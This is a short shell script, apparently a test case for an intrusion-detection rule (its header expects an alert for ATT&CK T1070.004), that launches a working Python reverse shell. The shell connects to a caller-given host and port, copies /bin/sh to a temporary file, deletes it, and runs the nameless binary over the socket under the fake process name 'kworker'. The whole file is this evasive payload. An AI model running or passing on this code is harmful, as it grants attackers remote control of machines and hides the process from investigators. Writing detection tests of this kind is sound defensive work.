#!/bin/sh
# @file python-unlinked-shell.sh
# @brief Python copies sh to a file, opens it, removes it and runs it by its descriptor on a connection: the file of the shell has no name left when it is executed.
# @author Santiago Caicedo
#
# source: running a deleted file with fexecve (ATT&CK T1070.004), applied to the python shell
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: high
# also: X1

dir=$(mktemp -d) || exit 1
exec python3 -c 'import socket,os,shutil,sys
s=socket.socket();s.connect((sys.argv[1],int(sys.argv[2])))
path=os.path.join(sys.argv[3],"cache")
shutil.copy("/bin/sh",path)
fd=os.open(path,os.O_RDONLY)
os.unlink(path)
[os.dup2(s.fileno(),n) for n in (0,1,2)]
os.execve(fd,["kworker","-i"],dict(os.environ))' "$1" "$2" "$dir"
